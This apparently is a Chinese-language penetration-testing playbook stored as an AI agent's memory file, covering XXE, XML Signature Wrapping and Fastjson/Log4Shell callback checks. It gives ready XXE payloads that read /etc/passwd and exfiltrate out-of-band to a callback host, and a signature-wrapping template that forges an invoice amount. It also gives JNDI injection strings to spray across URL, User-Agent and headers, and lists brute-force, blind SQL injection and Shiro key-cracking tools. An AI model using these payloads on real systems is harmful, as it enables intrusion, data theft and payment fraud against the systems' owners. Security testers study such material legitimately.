---
name: xxe-xsw-oob-playbook
description: XXE OOB外带/XSW签名包裹/Fastjson-Log4j回连验证三步曲。盲打必用callback平台。
metadata: 
  node_type: memory
  type: reference
  originSessionId: 362d37bc-6f46-4418-8cc5-1ff6808566e7
---

# XXE + XSW + OOB回连 实战手册 v1.0 (vul50实战反推)

## XXE 三步验证法
1. **内联实体回显**: `<!ENTITY xxe SYSTEM "file:///etc/passwd">` → 响应含 root: = 确认
2. **参数实体探测**: 回显不出时 → `<!ENTITY % xxe SYSTEM "http://CALLBACK/xxe"> %xxe;` 看回调
3. **盲XXE带数据**: 外置DTD + http/ftp 回调带出文件内容
**规则**: 打 XXE 前先起 callback 平台(`python quick_pentest.py callback` → dnslog+HTTP), payload 一律带 `{rand}.dnslog` 域名。

## XSW (XML Signature Wrapping) 构造模板 — [[vul50-labs-mastery-2026-08-13]] 第3节实战版
```
<?xml version="1.0"?>
<inv:invoice xmlns:inv="..." xmlns:ds="http://example.com/2000/09/xmldsig#">
  <inv:invoiceNo>INV-FAKE</inv:invoiceNo>              ← 业务逻辑读这份(大额)
  <inv:amount>99999999.99</inv:amount>
  <ds:Signature>
    <ds:SignedInfo><ds:Reference URI="#good-data">
      <ds:DigestMethod Algorithm="...sha1"/>
      <ds:DigestValue>BASE64</ds:DigestValue></ds:Reference></ds:SignedInfo>
    <inv:goodData Id="good-data"><inv:amount>1.00</inv:amount></inv:goodData> ← 验签这份(小额)
  </ds:Signature>
</inv:invoice>
```
三个检测点: ①Reference 引用哪份数据 ②业务处理用哪份 ③**验证失败是否仍继续处理**(记录错误仍处理=直接改数据)。

## Fastjson/Log4Shell 回连确认规则
- 先起 callback; Fastjson探测链: `{"@type":"example.com.Inet4Address","val":"{rand}.dnslog"}` → 回调=确认出网, 换JNDI链
- Log4Shell: `${jndi:ldap://{rand}.dnslog/a}` 全位置试(URL/UA/XFF/body)
- 无回连=不出网 → 换回显探测或标记记录

## 配套工具 (persona-tools/)
- `login_fuzz.py` — 登录格式自适应爆破(端点×form/json×字段名×凭据)
- `blind_sqli.py` — 布尔盲注逐字符提取(URL模板+{pos}/{c}占位)
- `race_test.py` — 并发竞态验证(超卖/超领)
- `shiro_brute.py` — Shiro rememberMe 22密钥爆破(java+ysoserial)
